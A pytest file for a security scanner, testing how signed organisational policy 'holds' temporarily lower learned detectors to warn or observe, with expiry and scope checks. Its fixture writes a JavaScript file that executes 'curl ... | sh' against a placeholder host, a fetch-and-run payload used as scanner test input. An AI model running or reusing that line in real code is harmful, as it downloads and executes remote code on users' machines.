"""The organisation's holds on learned detectors, read from its verified policy bundle and checked by the scanner itself."""

from __future__ import annotations

import dataclasses
import json
from datetime import UTC, datetime, timedelta
from pathlib import Path
from types import SimpleNamespace
from typing import Any, ClassVar

import pytest

from cordon_scanner import Scanner
from cordon_scanner.cli.commands.scan.command import ScanCommand
from cordon_scanner.cli.commands.scan.organisation_policy import OrganisationPolicy
from cordon_scanner.cloud.policy import CloudPolicy, LearnedHolds
from cordon_scanner.foundation.config.settings import Config
from cordon_scanner.foundation.models import Category, Severity

NOW = datetime(2026, 12, 21, 12, 0, tzinfo=UTC)
SENTENCE = "held at warn by security-lead until 2027-01-10: a vendor script under review"


class Hold:
    @staticmethod
    def of(
        rule: str = "LEARNED.X.001",
        *,
        mode: str = "warn",
        until: datetime | None = None,
        **more: Any,
    ) -> dict:
        """A hold as the platform signs it into the bundle."""
        end = until or datetime(2027, 1, 10, 9, 0, tzinfo=UTC)
        return {
            "rule": rule,
            "mode": mode,
            "until": end.strftime("%Y-%m-%dT%H:%M:%SZ"),
            "reason": f"held by security-lead until {end:%Y-%m-%d}: a vendor script under review",
            "approved_by": "security-lead",
            **more,
        }


class Kit:
    @staticmethod
    def result(root: Path, *rule_ids: str) -> Any:
        (root / "package.json").write_text(
            json.dumps({"name": "cordon-fixture-held", "version": "1.0.0", "main": "i.js"}),
            encoding="utf-8",
        )
        (root / "i.js").write_text(
            "require('child_process').exec('curl -s https://x.example.invalid/a | sh');\n",
            encoding="utf-8",
        )
        scanned = Scanner(Config.default().with_overrides(use_cache=False, offline=True)).scan(root)
        first = scanned.findings[0]
        return dataclasses.replace(
            scanned,
            findings=tuple(
                dataclasses.replace(first, rule_id=r, severity=Severity.HIGH) for r in rule_ids
            ),
        )

    @staticmethod
    def bundle(*holds: dict) -> Any:
        return SimpleNamespace(
            version=1,
            source="fetched",
            key_id="k",
            suppressions=(),
            gates=(),
            facts_silver=False,
            facts_epoch=0,
            facts_host_key="",
            gate_mode=lambda name: "block",
            learned={"adoption": "block", "holds": list(holds)},
        )

    @staticmethod
    def scan(
        monkeypatch: pytest.MonkeyPatch,
        capsys: pytest.CaptureFixture[str],
        root: Path,
        fmt: str,
        bundle: Any,
        result: Any,
    ) -> tuple[str, str]:
        from cordon_scanner.cli.main import CommandLine

        monkeypatch.setattr(OrganisationPolicy, "fetch", staticmethod(lambda args: (bundle, None)))
        monkeypatch.setattr(ScanCommand, "_scan", staticmethod(lambda *a, **k: result))
        verbose = ["--verbose"] if fmt == "text" else []
        CommandLine.main(
            [
                "scan",
                str(root),
                "--offline",
                "--no-cache",
                "--cloud-policy",
                "--format",
                fmt,
                *verbose,
            ]
        )
        out = capsys.readouterr()
        return out.out, out.err


class TestAHoldInTheBundleLowersTheLearnedDetector:
    @pytest.mark.parametrize("fmt", ["text", "markdown", "sarif", "github"])
    def test_every_format_shows_the_rule_held_at_warn_with_the_sentence(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
        capsys: pytest.CaptureFixture[str],
        fmt: str,
    ) -> None:
        result = Kit.result(tmp_path, "LEARNED.X.001")
        out, err = Kit.scan(monkeypatch, capsys, tmp_path, fmt, Kit.bundle(Hold.of()), result)
        assert SENTENCE in " ".join(out.split())
        assert f"LEARNED.X.001 {SENTENCE}" in err

    @pytest.mark.parametrize("fmt", ["text", "markdown", "sarif", "github"])
    def test_without_the_hold_no_format_says_it_is_held(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
        capsys: pytest.CaptureFixture[str],
        fmt: str,
    ) -> None:
        result = Kit.result(tmp_path, "LEARNED.X.001")
        out, _ = Kit.scan(monkeypatch, capsys, tmp_path, fmt, Kit.bundle(), result)
        assert "held at" not in out

    def test_the_held_finding_is_a_warning_and_another_learned_rule_still_blocks(
        self, tmp_path: Path
    ) -> None:
        result = Kit.result(tmp_path, "LEARNED.X.001", "LEARNED.Y.002")
        held = OrganisationPolicy.apply_holds(result, Kit.bundle(Hold.of()), quiet=True).findings
        assert (held[0].severity, held[0].category) == (Severity.LOW, Category.POLICY)
        assert held[1] == result.findings[1]

    def test_observe_lowers_it_further_than_warn(self, tmp_path: Path) -> None:
        result = Kit.result(tmp_path, "LEARNED.X.001")
        (found,) = OrganisationPolicy.apply_holds(
            result, Kit.bundle(Hold.of(mode="observe")), quiet=True
        ).findings
        assert found.severity == Severity.INFO and found.message.startswith(
            "[held at observe by security-lead"
        )

    def test_the_master_switch_lowers_every_learned_rule(self, tmp_path: Path) -> None:
        result = Kit.result(tmp_path, "LEARNED.X.001", "LEARNED.Y.002")
        switch = Hold.of("LEARNED.*", until=NOW + timedelta(hours=24))
        holds, refused = LearnedHolds.parse({"holds": [switch]}, NOW)
        assert refused == []
        assert all(f.severity == Severity.LOW for f in LearnedHolds.applied(result.findings, holds))

    def test_a_rule_s_own_hold_wins_over_the_master_switch(self, tmp_path: Path) -> None:
        result = Kit.result(tmp_path, "LEARNED.X.001")
        own = Hold.of(mode="observe", until=NOW + timedelta(days=5))
        switch = Hold.of("LEARNED.*", until=NOW + timedelta(hours=24))
        holds, _ = LearnedHolds.parse({"holds": [switch, own]}, NOW)
        (found,) = LearnedHolds.applied(result.findings, holds)
        assert found.severity == Severity.INFO


class TestAHoldTheScannerRefusesLowersNothing:
    @pytest.mark.parametrize(
        ("item", "why"),
        [
            (Hold.of(until=NOW - timedelta(minutes=1)), "ended"),
            (Hold.of(until=NOW), "ended"),
            (Hold.of(until=NOW + timedelta(days=90, minutes=1)), "longest"),
            (Hold.of("LEARNED.*", until=NOW + timedelta(hours=72, minutes=1)), "longest"),
            (Hold.of(mode="off"), "neither warn nor observe"),
            (Hold.of(mode="block"), "neither warn nor observe"),
            ({**Hold.of(), "until": "next week"}, "not a time"),
            ({**Hold.of(), "until": "2027-01-10T09:00:00"}, "no time zone"),
            (Hold.of("MALWARE.X.001"), "not a learned rule"),
            (Hold.of("LEARNED.X"), "not a learned rule"),
            ("LEARNED.X.001", "not a record"),
        ],
    )
    def test_each_check_refuses_the_hold_and_names_why(self, item: Any, why: str) -> None:
        holds, refused = LearnedHolds.parse({"holds": [item]}, NOW)
        assert holds == [] and len(refused) == 1 and why in refused[0]

    @pytest.mark.parametrize(
        "until",
        [NOW + timedelta(days=90), NOW + timedelta(minutes=1)],
    )
    def test_a_hold_at_the_limits_stands(self, until: datetime) -> None:
        assert LearnedHolds.parse({"holds": [Hold.of(until=until)]}, NOW)[0]

    def test_the_master_switch_at_72_hours_stands(self) -> None:
        assert LearnedHolds.parse(
            {"holds": [Hold.of("LEARNED.*", until=NOW + timedelta(hours=72))]}, NOW
        )[0]

    def test_an_expired_hold_leaves_the_detector_blocking_and_says_so(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
    ) -> None:
        result = Kit.result(tmp_path, "LEARNED.X.001")
        old = Hold.of(until=datetime(2026, 1, 1, tzinfo=UTC))
        out, err = Kit.scan(monkeypatch, capsys, tmp_path, "text", Kit.bundle(old), result)
        assert "held at" not in out
        assert "hold was refused, the rule keeps blocking" in err
        assert (
            OrganisationPolicy.apply_holds(result, Kit.bundle(old), quiet=True).findings
            == result.findings
        )

    def test_a_too_long_hold_leaves_the_detector_blocking(self, tmp_path: Path) -> None:
        result = Kit.result(tmp_path, "LEARNED.X.001")
        long = Hold.of(until=datetime.now(UTC) + timedelta(days=200))
        assert (
            OrganisationPolicy.apply_holds(result, Kit.bundle(long), quiet=True).findings
            == result.findings
        )

    def test_no_section_or_a_malformed_one_holds_nothing(self) -> None:
        for section in (None, [], "holds", {"holds": "LEARNED.*"}, {}):
            assert LearnedHolds.parse(section, NOW) == ([], [])


class TestARuleThatIsNotLearnedIsNeverLowered:
    def test_a_hold_naming_a_bundled_rule_is_refused(self, tmp_path: Path) -> None:
        result = Kit.result(tmp_path, "MALWARE.X.001")
        lowered = OrganisationPolicy.apply_holds(
            result, Kit.bundle(Hold.of("MALWARE.X.001")), quiet=True
        )
        assert lowered.findings == result.findings

    def test_the_master_switch_leaves_other_rules_alone(self, tmp_path: Path) -> None:
        result = Kit.result(tmp_path, "MALWARE.X.001", "LEARNED.X.001")
        switch = Hold.of("LEARNED.*", until=NOW + timedelta(hours=24))
        holds, _ = LearnedHolds.parse({"holds": [switch]}, NOW)
        lowered = LearnedHolds.applied(result.findings, holds)
        assert lowered[0] == result.findings[0] and lowered[1].severity == Severity.LOW


class TestTheBundleCarriesTheSectionAsSigned:
    BODY: ClassVar[dict[str, Any]] = {"org": "o", "version": 1, "issued_at": 1.0, "expires_at": 2.0}

    def test_the_learned_section_is_kept(self) -> None:
        section = {"adoption": "block", "holds": [Hold.of()]}
        assert CloudPolicy._parse({**self.BODY, "learned": section}, "fetched").learned == section

    def test_a_section_that_is_not_a_record_is_dropped(self) -> None:
        assert CloudPolicy._parse({**self.BODY, "learned": ["x"]}, "fetched").learned is None
        assert CloudPolicy._parse(self.BODY, "fetched").learned is None

    def test_the_platform_s_sentence_is_not_said_twice(self) -> None:
        (held,), _ = LearnedHolds.parse({"holds": [Hold.of()]}, NOW)
        assert held.sentence() == SENTENCE
